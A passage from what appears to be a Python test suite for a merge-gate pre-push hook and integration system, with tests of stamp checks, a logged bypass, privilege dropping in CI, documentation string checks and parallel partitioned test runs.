    (foreign / ".git/hooks/pre-push").write_text("#!/bin/sh\necho mine\n")
    result = run(["bash", str(INSTALL_HOOKS)], foreign, env, check=False)
    assert result.returncode != 0 and "not the merge-gate hook" in result.stderr, result.stderr

    stamps = repo / ".local/merge-gate"
    stamps.mkdir(parents=True)

    def push(*extra, bypass=None, cwd=repo):
        e = dict(env)
        if bypass is not None:
            e["MERGE_GATE_BYPASS"] = bypass
        return run(["git", "push", "origin", *extra], cwd, e, check=False)

    (repo / "b.txt").write_text("b\n")
    sha = commit_all(repo, env, "toy: b")
    tree = git(repo, env, "rev-parse", "HEAD^{tree}")
    result = push("main")
    assert result.returncode != 0 and "has no merge-gate stamp" in result.stderr, result.stderr
    assert git(repo, env, "ls-remote", "origin", "refs/heads/main").split()[0] == first
    assert push("main:refs/heads/topic").returncode == 0, "another branch is not the hook's concern"
    # A stamp for another tree: refused.
    (stamps / f"{sha}.ok").write_text(f"sha={sha}\ntree={git(repo, env, 'rev-parse', first + '^{tree}')}\n")
    result = push("main")
    assert result.returncode != 0 and "for another tree" in result.stderr, result.stderr
    # A matching stamp: accepted.
    (stamps / f"{sha}.ok").write_text(f"sha={sha}\ntree={tree}\ndate=2026-12-04T00:00:00Z\nsummary=merge-gate: PASS\n")
    result = push("main")
    assert result.returncode == 0, result.stderr
    assert git(repo, env, "ls-remote", "origin", "refs/heads/main").split()[0] == sha
    # Deleting main is refused.
    result = push(":main")
    assert result.returncode != 0 and "refusing to delete refs/heads/main" in result.stderr, result.stderr
    # A push from a worktree: the main checkout's stamps count.
    wt = tmp / "hook-worktree"
    git(repo, env, "worktree", "add", "-q", "-b", "wt", str(wt), "main")
    (wt / "c.txt").write_text("c\n")
    wsha = commit_all(wt, env, "toy: c from a worktree")
    result = push("HEAD:main", cwd=wt)
    assert result.returncode != 0 and "has no merge-gate stamp" in result.stderr, result.stderr
    (stamps / f"{wsha}.ok").write_text(f"sha={wsha}\ntree={git(wt, env, 'rev-parse', 'HEAD^{tree}')}\n")
    assert push("HEAD:main", cwd=wt).returncode == 0
    # The bypass: accepted, printed and logged with its reason.
    git(repo, env, "merge", "-q", "--ff-only", "wt")
    (repo / "d.txt").write_text("d\n")
    unstamped = commit_all(repo, env, "toy: d")
    assert push("main", bypass="").returncode != 0, "an empty bypass is no bypass"
    result = push("main", bypass="gate host down, operator approved")
    assert result.returncode == 0 and "MERGE GATE BYPASSED" in result.stderr, result.stderr
    log = (stamps / "bypass.log").read_text()
    assert f"sha={unstamped}" in log and "reason=gate host down, operator approved" in log and "ref=refs/heads/main" in log, log


# ── 6. Make's default goal and the documentation ──────────────────────────────────────────────────────────────
def check_tmpdir_worst_case():
    """The longest TMPDIR a real steps unit gives its steps fits merge-gate.sh's default limit, from the texts that
    make it: lead-integrate.sh's gate root and run name, merge-gate.sh's work directory template and limit."""
    integrate, gate = INTEGRATE.read_text(), GATE.read_text()
    assert "gate_root=${MERGE_GATE_ROOT:-/srv/merge-gate}" in integrate and "gate_runs=$gate_root/runs" in integrate
    assert "  run=$gate_runs/run.${sha:0:12}.${mode:0:1}${label:0:1}.$(date +%H%M%S).$$\n" in integrate
    assert "-p Environment=MERGE_GATE_TMPDIR=\"$run\"" in integrate
    assert 'work=$(mktemp -d "$parent/merge-gate.XXXXXX")' in gate and gate.count("${MERGE_GATE_TMPDIR_MAX:-80}") == 2
    pid = len(str(2 ** 22))  # PID_MAX_LIMIT on 64-bit Linux: pid_max never exceeds 4194304, seven digits
    worst = len("/srv/merge-gate/runs/run.") + 12 + 1 + 2 + 1 + 6 + 1 + pid + len("/merge-gate.XXXXXX") + len("/tmp")
    assert worst == 77, worst
    # terraform's and tofu's plugin sockets need about 17 bytes more (observed limit 88), forkserver's 28 (107 at most).
    assert worst <= 80 and 80 + 17 <= 107 and worst + 28 <= 107


def check_default_goal_and_docs():
    makefile = (ROOT / "Makefile").read_text()
    assert ".DEFAULT_GOAL := help" in makefile
    dry = run(["make", "-n"], ROOT, os.environ).stdout
    assert dry and all(line.startswith("echo ") for line in dry.splitlines()), dry  # the default goal only prints
    out = run(["make", "-s"], ROOT, os.environ).stdout
    for target in ("setup-controller", "install-hooks", "lead-integrate.sh"):
        assert target in out, target
    assert run(["make", "-n", "setup-controller"], ROOT, os.environ).stdout.count("venv --clear") == 1
    assert run(["make", "-n", "install-hooks"], ROOT, os.environ).stdout.strip() == "scripts/install-hooks.sh"
    readme = (ROOT / "README.md").read_text()
    assert "make setup-controller" in readme and "requirements-agents.txt" in readme
    assert "scripts/merge-gate.sh" in (ROOT / "AGENTS.md").read_text()
    guide = " ".join((ROOT / "docs/guides/engineering-orchestration.md").read_text().split())
    for needle in ("scripts/lead-integrate.sh", "MERGE_GATE_BYPASS", "claude-gate", "--accept-gate-change",
                   "--no-verify", "branch protection", "/srv/merge-gate", "systemd-run", "RestrictSUIDSGID=yes",
                   "harness docs index", "agent-worker.sh configs", "ProtectProc=invisible", "CHECKS-PASS",
                   "it does not prove a hostile candidate harmless", "MOVED RUN STEP", "at.allow", "bundle create",
                   "git apply --numstat -z", "an unlisted workflow may only have `workflow_dispatch`",
                   "PrivateNetwork=yes", "IPAddressDeny=", "What else stays reachable from the steps:",
                   "address is reachable from the steps unit", "ADDED RUN STEP",
                   "Running git interactively as the lead inside a worker clone is unsafe", "transfer.fsckObjects=true",
                   "gitleaks:allow", "**recursively**"):
        assert needle in guide, needle
    for script in (GATE, INTEGRATE, HOOK, INSTALL_HOOKS):
        subprocess.run(["bash", "-n", str(script)], check=True)
        assert os.access(script, os.X_OK), script
    assert "set -euo pipefail" in INTEGRATE.read_text()


def drop_root():
    """CI runs this file as root in its container. The gate's protections are file modes (a plan the gate cannot
    write, a read-only code copy) and file modes do not bind root, so the gate rightly refuses there. The cases run
    as an unprivileged account instead, as they do everywhere else; nothing is skipped."""
    if os.geteuid() != 0:
        return
    home = tempfile.mkdtemp(prefix="merge-gate-home.")
    atexit.register(shutil.rmtree, home, True)  # nobody owns it from here on, and removes it when the run ends
    os.chown(home, 65534, 65534)
    os.setgroups([])
    os.setgid(65534)
    os.setuid(65534)
    # The checkout belongs to another account now: git must still read it; everything written goes to temporary
    # directories created after this point.
    os.environ.update(HOME=home, USER="nobody", LOGNAME="nobody", GIT_CONFIG_COUNT="1",
                      GIT_CONFIG_KEY_0="safe.directory", GIT_CONFIG_VALUE_0="*", PYTHONDONTWRITEBYTECODE="1")


PR_GET_DUMPABLE, PR_SET_DUMPABLE = 3, 4


def make_dumpable():
    """Leave this process as a lead's process is (#831, remote validate run 1391): dumpable. The kernel clears the flag
    when a process changes its uid, so after drop_root() (CI, as root) this process and the check workers forked from
    it were not dumpable. Then their /proc/<pid>/cwd cannot be read even by their own account, and the integration's
    release (the work package 590 process scan, rightly failing closed on a process of the lead's it cannot read)
    kept every worktree. Set again here, whatever started this file; prctl(PR_SET_DUMPABLE, 1) needs no privilege."""
    import ctypes
    libc = ctypes.CDLL(None, use_errno=True)
    if libc.prctl(PR_SET_DUMPABLE, 1, 0, 0, 0) != 0 or libc.prctl(PR_GET_DUMPABLE, 0, 0, 0, 0) != 1:
        sys.exit(f"merge gate: this process could not be made dumpable (errno {ctypes.get_errno()}): the integration "
                 "checks' worktree release would fail closed on it")


def run_isolated(check) -> tuple[str, float, str]:
    """One check in its own temporary directory: (name, seconds, traceback or ""). Every process it started ends with
    it, passed or failed (tests/fixtures/reaper.py: by the mark in its environment or by its working directory or an
    open file below the check's directory, which is what finds a stub unit's processes with their fixed environment)."""
    import traceback
    start = time.monotonic()
    try:
        with tempfile.TemporaryDirectory(prefix="merge-gate-test.") as tmp, reaper.scope(tmp):
            check(Path(tmp))
        return check.__name__, time.monotonic() - start, ""
    except BaseException:  # noqa: BLE001 (reported by name in the parent, which fails)
        return check.__name__, time.monotonic() - start, traceback.format_exc()


# Independent checks: each builds its own toy repositories, stubs and environment in its own temporary directory and
# reads nothing another one writes, so they run in parallel processes (TASK-112: 360 s serially, bounded by
# check_integration, the longest, when they overlap). The slowest first. MERGE_GATE_TEST_JOBS=1 (or TEST_JOBS=1, which the
# gate exports when its CPUs allow one worker per step) runs them in order in this process, as before.
CHECKS = ("check_integration", "check_gate_collect", "check_gate_review_points", "check_gate_signals", "check_gate_stop", "check_integration_gate_account", "check_integration_drivers", "check_tool_verification",
          "check_integration_regular_reads", "check_gate", "check_integration_attribute_reads",
          "check_integration_tripwires_diff_config", "check_integration_public_ipv4_errors", "check_integration_git_env",
          "check_integration_binary_tripwires", "check_weakened_gate", "check_integration_unicode_fingerprint",
          "check_integration_bootstrap", "check_integration_worktree_config", "check_integration_self_rewrite",
          "check_integration_env_overrides", "check_parser", "check_gate_attribute_reads", "check_hook", "check_tools", "check_providers",
          "check_clean_nested_c1", "check_gate_concurrency", "check_gate_budget", "check_report", "check_integration_report", "check_integration_leftovers",
          "check_integration_main_parser", "check_integration_killed", "check_budget_fixture",
          "check_integration_candidate_skip", "check_integration_scans", "check_integration_remote",
          "check_integration_remote_failures", "check_integration_remote_tools",
          "check_integration_worktree_lifecycle")
# The parts the validation runs as separate steps (TASK-112): MERGE_GATE_TEST_PART=<part> runs that part's checks, and
# BASICS_PART also the checks before and after them (the real workflows, the role, the default goal, the worst
# TMPDIR); unset, everything runs, as before. Balanced from measured seconds with one worker each (2026-12-08:
# check_integration 208 alone, the others about 110 per part). Every check is in exactly one part and validate.yml has
# one step per part (check_parts): a check added to CHECKS fails until it is given a part.
PARTS = {
    "integration": ("check_integration",),
    "others-1": ("check_integration_report", "check_integration_drivers", "check_gate", "check_integration_killed",
                 "check_integration_attribute_reads", "check_weakened_gate", "check_integration_unicode_fingerprint",
                 "check_gate_review_points", "check_integration_env_overrides", "check_gate_signals",
                 "check_gate_attribute_reads", "check_integration_remote"),
    "others-2": ("check_integration_candidate_skip", "check_tool_verification", "check_gate_stop",
                 "check_integration_regular_reads", "check_integration_leftovers", "check_gate_collect",
                 "check_integration_binary_tripwires", "check_integration_git_env", "check_integration_bootstrap",
                 "check_parser", "check_report", "check_clean_nested_c1", "check_budget_fixture",
                 "check_integration_remote_failures", "check_integration_worktree_lifecycle"),
    "others-3": ("check_integration_gate_account", "check_integration_scans", "check_gate_concurrency", "check_gate_budget",
                 "check_integration_main_parser", "check_integration_tripwires_diff_config",
                 "check_integration_public_ipv4_errors", "check_integration_worktree_config",
                 "check_integration_self_rewrite", "check_providers", "check_hook", "check_tools",
                 "check_integration_remote_tools"),
}
BASICS_PART = "others-3"
PART_STEP = re.compile(r"^MERGE_GATE_TEST_PART=([a-z0-9-]+) \.venv/bin/python tests/merge-gate\.py$")


def check_parts(workflow_steps: list[dict]) -> None:
    """Every check in exactly one part; validate.yml runs each part once, as its own step, and this file only that
    way (a step without a part would run everything a second time)."""
    listed = [name for names in PARTS.values() for name in names]
    assert sorted(listed) == sorted(CHECKS) and len(set(listed)) == len(listed), \
        f"parts and checks differ: {sorted(set(listed) ^ set(CHECKS))} (each check in exactly one part)"
    assert BASICS_PART in PARTS
    runs = [line.strip() for step in workflow_steps for line in str(step.get("run") or "").splitlines()
            if "tests/merge-gate.py" in line]
    found = [m.group(1) for m in map(PART_STEP.match, runs) if m]
    assert len(found) == len(runs) and sorted(found) == sorted(PARTS), \
        f"validate.yml must run each part of tests/merge-gate.py once, as `MERGE_GATE_TEST_PART=<part> .venv/bin/python tests/merge-gate.py`: {runs}"


def selected_part() -> tuple[str, list[str]]:
    """(part or "", the names of the checks to run) from MERGE_GATE_TEST_PART."""
    part = os.environ.get("MERGE_GATE_TEST_PART", "")
    if not part:
        return "", list(CHECKS)
    if part not in PARTS:
        sys.exit(f"merge gate: MERGE_GATE_TEST_PART={part!r} is not one of {', '.join(PARTS)}")
    return part, [name for name in CHECKS if name in PARTS[part]]


def main():
    drop_root()
    make_dumpable()  # after drop_root, before the check workers are forked: they inherit it
    reaper.install()  # after drop_root: it ends processes of the account the checks run as
    part, names = selected_part()
    check_parts([step for job in M.load(ROOT, "validate.yml")["jobs"].values() for step in job["steps"]])
    basics = part in ("", BASICS_PART)
    if basics:
        check_real_workflows()
        check_role()
    checks = [globals()[name] for name in names]
    # MERGE_GATE_TEST_JOBS by hand, else TEST_JOBS (the gate's bound when it runs this as a step), else half the CPUs
    # granted (tests/fixtures/budget.py).
    jobs = int(os.environ.get("MERGE_GATE_TEST_JOBS") or budget.jobs(len(checks)))
    if jobs == 1:
        results = [run_isolated(check) for check in checks]
    else:
        import concurrent.futures
        import multiprocessing
        # fork: the children start from this module as loaded (forkserver would open a socket in TMPDIR, whose path the
        # merge gate keeps short).
        with concurrent.futures.ProcessPoolExecutor(jobs, mp_context=multiprocessing.get_context("fork")) as pool:
            results = list(pool.map(run_isolated, checks))
    failed = [(name, error) for name, _, error in results if error]
    for name, seconds, error in results:
        print(f"{'FAIL' if error else 'ok  '} {name} ({seconds:.1f}s)")
    for name, error in failed:
        print(f"--- {name} ---\n{error}", file=sys.stderr)
    if failed:
        sys.exit(f"merge gate: {len(failed)} check(s) failed: {', '.join(name for name, _ in failed)}")
    if basics:
        check_default_goal_and_docs()
        check_tmpdir_worst_case()
    if part:
        print(f"merge gate: part {part} ok: {len(names)} of {len(CHECKS)} checks{', with the basics' if basics else ''} ({jobs} jobs)")
    else:
        print(f"merge gate: parser, tools, gate, integration, pre-push hook, role and default goal ok ({jobs} jobs)")


if __name__ == "__main__":
    main()
